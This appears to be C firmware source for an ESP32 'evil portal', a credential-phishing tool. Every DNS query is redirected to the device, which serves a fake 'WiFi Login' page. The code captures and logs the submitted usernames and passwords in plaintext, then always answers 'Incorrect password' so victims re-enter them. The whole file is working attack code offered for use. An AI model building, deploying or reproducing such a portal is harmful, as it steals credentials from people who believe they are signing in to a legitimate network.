#include "evil_portal.h"
#include "lwip/sockets.h"
#include "lwip/inet.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "freertos/portmacro.h"
#include "esp_log.h"
#include <string.h>
#include <stdlib.h>
#include <ctype.h>
#include <stdio.h>

static const char *TAG = "portal";

static const char s_login_page[] =
    "<!doctype html><html><head><meta name=viewport content='width=device-width,initial-scale=1'>"
    "<title>WiFi Login</title><style>"
    "body{font-family:sans-serif;background:#eef2f7;margin:0;padding:24px}"
    ".card{max-width:380px;margin:40px auto;background:#fff;border-radius:12px;padding:24px;"
    "box-shadow:0 4px 18px rgba(0,0,0,.15)}h2{margin:0 0 12px;color:#1f2937}"
    "p{color:#475569}input{width:100%;padding:12px;margin:8px 0;border:1px solid #cbd5e1;"
    "border-radius:8px;box-sizing:border-box;font-size:15px}"
    "button{width:100%;padding:12px;background:#2563eb;color:#fff;border:0;border-radius:8px;"
    "font-size:16px;margin-top:8px}"
    "</style></head><body><div class=card><h2>WiFi Login</h2>"
    "<p>Sign in to continue browsing.</p>"
    "<form method=POST action=/login>"
    "<input name=user placeholder='Username or email' autocomplete=off>"
    "<input name=pass type=password placeholder='Password'>"
    "<button type=submit>Connect</button></form></div></body></html>";

static const char s_fail_page[] =
    "<!doctype html><html><head><meta name=viewport content='width=device-width,initial-scale=1'>"
    "<title>WiFi Login</title><style>"
    "body{font-family:sans-serif;background:#eef2f7;margin:0;padding:24px}"
    ".card{max-width:380px;margin:40px auto;background:#fff;border-radius:12px;padding:24px;"
    "box-shadow:0 4px 18px rgba(0,0,0,.15)}h2{margin:0 0 12px;color:#b91c1c}"
    "p{color:#475569}input{width:100%;padding:12px;margin:8px 0;border:1px solid #cbd5e1;"
    "border-radius:8px;box-sizing:border-box;font-size:15px}"
    "button{width:100%;padding:12px;background:#2563eb;color:#fff;border:0;border-radius:8px;"
    "font-size:16px;margin-top:8px}"
    "</style></head><body><div class=card><h2>Incorrect password</h2>"
    "<p>Please try again.</p>"
    "<form method=POST action=/login>"
    "<input name=user placeholder='Username or email' autocomplete=off>"
    "<input name=pass type=password placeholder='Password'>"
    "<button type=submit>Connect</button></form></div></body></html>";

static volatile bool s_running;
static volatile bool s_dns_up;
static volatile bool s_http_up;
static TaskHandle_t s_dns_task;
static TaskHandle_t s_http_task;
static portMUX_TYPE s_mux = portMUX_INITIALIZER_UNLOCKED;
static char s_user[33];
static char s_pass[33];
static volatile int s_cred_count;

static void store_cred(const char *user, const char *pass)
{
    portENTER_CRITICAL(&s_mux);
    strncpy(s_user, user, sizeof(s_user) - 1);
    s_user[sizeof(s_user) - 1] = '\0';
    strncpy(s_pass, pass, sizeof(s_pass) - 1);
    s_pass[sizeof(s_pass) - 1] = '\0';
    s_cred_count++;
    portEXIT_CRITICAL(&s_mux);
    ESP_LOGI(TAG, "captured credentials user='%s' pass='%s'", user, pass);
}

int portal_cred_count(void)
{
    return s_cred_count;
}

void portal_get_last_cred(char *user, size_t user_len, char *pass, size_t pass_len)
{
    if (!user || !pass || user_len == 0 || pass_len == 0) {
        return;
    }
    portENTER_CRITICAL(&s_mux);
    strncpy(user, s_user, user_len - 1);
    user[user_len - 1] = '\0';
    strncpy(pass, s_pass, pass_len - 1);
    pass[pass_len - 1] = '\0';
    portEXIT_CRITICAL(&s_mux);
}

void portal_get_status(bool *dns_up, bool *http_up)
{
    if (dns_up) {
        *dns_up = s_dns_up;
    }
    if (http_up) {
        *http_up = s_http_up;
    }
}

static void dns_task(void *arg)
{
    (void)arg;
    int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_IP);
    if (sock < 0) {
        ESP_LOGE(TAG, "dns socket failed");
        s_dns_task = NULL;
        vTaskDelete(NULL);
        return;
    }

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(53);
    addr.sin_addr.s_addr = htonl(INADDR_ANY);

    if (bind(sock, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        ESP_LOGE(TAG, "dns bind failed");
        close(sock);
        s_dns_task = NULL;
        vTaskDelete(NULL);
        return;
    }

    struct timeval tv = { .tv_sec = 0, .tv_usec = 300000 };
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    s_dns_up = true;
    ESP_LOGI(TAG, "DNS server up");

    uint8_t buf[512];
    uint8_t out[512];
    while (s_running) {
        struct sockaddr_in src;
        socklen_t slen = sizeof(src);
        int len = recvfrom(sock, buf, sizeof(buf), 0, (struct sockaddr *)&src, &slen);
        if (len < 12) {
            continue;
        }

        int pos = 12;
        while (pos < len) {
            uint8_t b = buf[pos];
            if (b == 0) {
                pos++;
                break;
            }
            if ((b & 0xC0) == 0xC0) {
                pos += 2;
                break;
            }
            pos += 1 + b;
        }
        if (pos + 4 > len) {
            continue;
        }
        pos += 4;

        if (pos + 16 > (int)sizeof(out)) {
            continue;
        }
        memcpy(out, buf, (size_t)pos);
        out[2] = 0x81;
        out[3] = 0x80;
        out[6] = 0x00;
        out[7] = 0x01;
        out[8] = 0x00;
        out[9] = 0x00;
        out[10] = 0x00;
        out[11] = 0x00;

        static const uint8_t ans[] = {
            0xC0, 0x0C,
            0x00, 0x01,
            0x00, 0x01,
            0x00, 0x00, 0x00, 0x3C,
            0x00, 0x04,
            192, 168, 4, 1,
        };
        memcpy(out + pos, ans, sizeof(ans));
        int rlen = pos + (int)sizeof(ans);
        sendto(sock, out, rlen, 0, (struct sockaddr *)&src, slen);
    }

    s_dns_up = false;
    close(sock);
    ESP_LOGI(TAG, "DNS server stopped");
    s_dns_task = NULL;
    vTaskDelete(NULL);
}

static int send_all(int fd, const char *buf, int len)
{
    int sent = 0;
    while (sent < len) {
        int r = send(fd, buf + sent, len - sent, 0);
        if (r <= 0) {
            return -1;
        }
        sent += r;
    }
    return 0;
}

static void send_page(int fd, const char *page)
{
    char hdr[160];
    int plen = (int)strlen(page);
    int n = snprintf(hdr, sizeof(hdr),
                     "HTTP/1.1 200 OK\r\n"
                     "Content-Type: text/html; charset=utf-8\r\n"
                     "Content-Length: %d\r\n"
                     "Connection: close\r\n\r\n", plen);
    if (n > 0) {
        send_all(fd, hdr, n);
        send_all(fd, page, plen);
    }
}

static int ci_prefix(const char *s, const char *p)
{
    while (*p) {
        char a = *s++;
        char b = *p++;
        if (a >= 'A' && a <= 'Z') {
            a = (char)(a + 32);
        }
        if (b >= 'A' && b <= 'Z') {
            b = (char)(b + 32);
        }
        if (a != b) {
            return 0;
        }
    }
    return 1;
}

static int find_content_length(const char *req, const char *hdr_end)
{
    for (const char *p = req; p + 15 <= hdr_end; p++) {
        if (ci_prefix(p, "content-length:")) {
            return atoi(p + 15);
        }
    }
    return 0;
}

static void url_decode(const char *src, int srclen, char *dst, size_t dstlen)
{
    size_t j = 0;
    for (int i = 0; i < srclen && j + 1 < dstlen; i++) {
        char c = src[i];
        if (c == '+') {
            c = ' ';
        } else if (c == '%' && i + 2 < srclen &&
                   isxdigit((unsigned char)src[i + 1]) &&
                   isxdigit((unsigned char)src[i + 2])) {
            char hex[3] = { src[i + 1], src[i + 2], 0 };
            c = (char)strtol(hex, NULL, 16);
            i += 2;
        }
        dst[j++] = c;
    }
    dst[j] = '\0';
}

static int extract_field(const char *body, const char *key, char *out, size_t outlen)
{
    char pat[16];
    snprintf(pat, sizeof(pat), "%s=", key);
    const char *p = body;
    while ((p = strstr(p, pat)) != NULL) {
        if (p == body || p[-1] == '&') {
            p += strlen(pat);
            const char *end = p;
            while (*end && *end != '&' && *end != ' ' && *end != '\r' && *end != '\n') {
                end++;
            }
            url_decode(p, (int)(end - p), out, outlen);
            return 1;
        }
        p++;
    }
    return 0;
}

static void handle_client(int fd)
{
    struct timeval tv = { .tv_sec = 1, .tv_usec = 0 };
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));

    char req[1800];
    int total = 0;
    int need = 0;
    char *hdr_end = NULL;

    while (total < (int)sizeof(req) - 1) {
        int r = recv(fd, req + total, sizeof(req) - 1 - (size_t)total, 0);
        if (r <= 0) {
            break;
        }
        total += r;
        req[total] = '\0';

        if (!hdr_end) {
            hdr_end = strstr(req, "\r\n\r\n");
            if (hdr_end) {
                need = find_content_length(req, hdr_end);
            }
        }
        if (hdr_end) {
            int have = total - (int)((hdr_end + 4) - req);
            if (have >= need) {
                break;
            }
        }
    }

    if (!hdr_end) {
        return;
    }

    const char *body = hdr_end + 4;
    if (strncmp(req, "POST ", 5) == 0) {
        char user[33] = {0};
        char pass[33] = {0};
        int got_u = extract_field(body, "user", user, sizeof(user));
        int got_p = extract_field(body, "pass", pass, sizeof(pass));
        if (got_u || got_p) {
            store_cred(user, pass);
        }
        send_page(fd, s_fail_page);
    } else {
        send_page(fd, s_login_page);
    }
}

static void http_task(void *arg)
{
    (void)arg;
    int srv = socket(AF_INET, SOCK_STREAM, IPPROTO_IP);
    if (srv < 0) {
        ESP_LOGE(TAG, "http socket failed");
        s_http_task = NULL;
        vTaskDelete(NULL);
        return;
    }

    int opt = 1;
    setsockopt(srv, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(80);
    addr.sin_addr.s_addr = htonl(INADDR_ANY);

    if (bind(srv, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        ESP_LOGE(TAG, "http bind failed");
        close(srv);
        s_http_task = NULL;
        vTaskDelete(NULL);
        return;
    }
    if (listen(srv, 4) < 0) {
        ESP_LOGE(TAG, "http listen failed");
        close(srv);
        s_http_task = NULL;
        vTaskDelete(NULL);
        return;
    }

    s_http_up = true;
    ESP_LOGI(TAG, "HTTP server up");

    while (s_running) {
        fd_set rfds;
        FD_ZERO(&rfds);
        FD_SET(srv, &rfds);
        struct timeval tv = { .tv_sec = 0, .tv_usec = 200000 };
        int sel = select(srv + 1, &rfds, NULL, NULL, &tv);
        if (sel <= 0) {
            continue;
        }

        struct sockaddr_in cli;
        socklen_t clen = sizeof(cli);
        int c = accept(srv, (struct sockaddr *)&cli, &clen);
        if (c < 0) {
            continue;
        }
        handle_client(c);
        close(c);
    }

    s_http_up = false;
    close(srv);
    ESP_LOGI(TAG, "HTTP server stopped");
    s_http_task = NULL;
    vTaskDelete(NULL);
}

esp_err_t portal_start(void)
{
    if (s_running) {
        return ESP_OK;
    }
    s_running = true;
    s_dns_up = false;
    s_http_up = false;

    if (xTaskCreate(dns_task, "portal_dns", 4096, NULL, 5, &s_dns_task) != pdPASS) {
        s_running = false;
        return ESP_ERR_NO_MEM;
    }
    if (xTaskCreate(http_task, "portal_http", 6144, NULL, 5, &s_http_task) != pdPASS) {
        s_running = false;
        return ESP_ERR_NO_MEM;
    }
    return ESP_OK;
}

void portal_stop(void)
{
    if (!s_running && !s_dns_task && !s_http_task) {
        return;
    }
    s_running = false;
    for (int i = 0; i < 200; i++) {
        if (!s_dns_task && !s_http_task) {
            break;
        }
        vTaskDelay(pdMS_TO_TICKS(10));
    }
    s_dns_up = false;
    s_http_up = false;
}

void portal_reset(void)
{
    portENTER_CRITICAL(&s_mux);
    s_cred_count = 0;
    s_user[0] = '\0';
    s_pass[0] = '\0';
    portEXIT_CRITICAL(&s_mux);
}
